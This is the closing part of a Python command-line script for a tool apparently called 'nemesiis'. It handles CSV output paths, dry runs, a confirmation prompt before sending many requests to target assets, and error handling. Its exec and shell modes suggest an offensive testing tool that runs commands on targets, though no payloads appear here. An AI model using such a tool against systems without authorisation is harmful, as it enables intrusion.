    fixed = ui.widths["target"] + 2 * ui.widths["idx"] + 43
    # The table has to fit the column it is printed into: at 80 columns a floor
    # of 20 for the evidence column pushed the header past the right edge.
    ui.widths["detail"] = max(10, ui.rule_width - fixed)

    csv_path = None
    if not running and not args.no_csv and not args.dry_run:
        csv_path = args.csv or "nemesiis-results-%s.csv" % datetime.now().strftime("%Y%m%d-%H%M%S")
        directory = os.path.dirname(os.path.abspath(csv_path))
        if os.path.isdir(csv_path):
            parser.error("--csv points at a directory: %s" % csv_path,
                         kind="csv_dir", headline="bad csv path")
        if not os.path.isdir(directory):
            parser.error("output directory does not exist: %s" % directory,
                         kind="csv_dir", headline="bad csv path")

    print_banner(ui, opts, targets, csv_path)

    if args.dry_run:
        if running:
            return dry_run_exec(targets[0], opts, ui)
        return dry_run(targets, opts, ui)

    if running:
        if opts.shell:
            return shell_mode(targets[0], opts, ui)
        return exec_mode(targets[0], opts, ui)

    if not args.yes and sys.stdin.isatty() and len(targets) > 1:
        estimate = len(targets) * len(vehicles_for(opts))
        ui.write("about to send up to %s requests to %d asset(s) with %d threads"
                 % (fmt_count(estimate), len(targets), opts.threads))
        try:
            answer = input("continue? [y/N] ").strip().lower()
        except EOFError:
            answer = ""
        if answer not in ("y", "yes", "s", "si", "sí"):
            ui.write("aborted")
            return 2
        ui.rule()

    return run(targets, opts, ui, csv_path)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except BrokenPipeError:
        # Downstream closed the pipe (head, less, a CI log truncator). Not an error.
        try:
            sys.stdout.close()
        except Exception:
            pass
        os._exit(0)
    except KeyboardInterrupt:
        try:
            Console(colour=True).write("\n  " + snark("interrupt"))
        except Exception:
            pass
        os._exit(130)
    except SystemExit:
        raise
    except Exception as exc:  # noqa: BLE001 - last line of defence, always explain
        try:
            fail("unexpected failure", "%s: %s" % (type(exc).__name__, exc), "unexpected",
                 "re-run with -v; if it repeats, the traceback is the useful part", code=1)
        except SystemExit:
            os._exit(1)
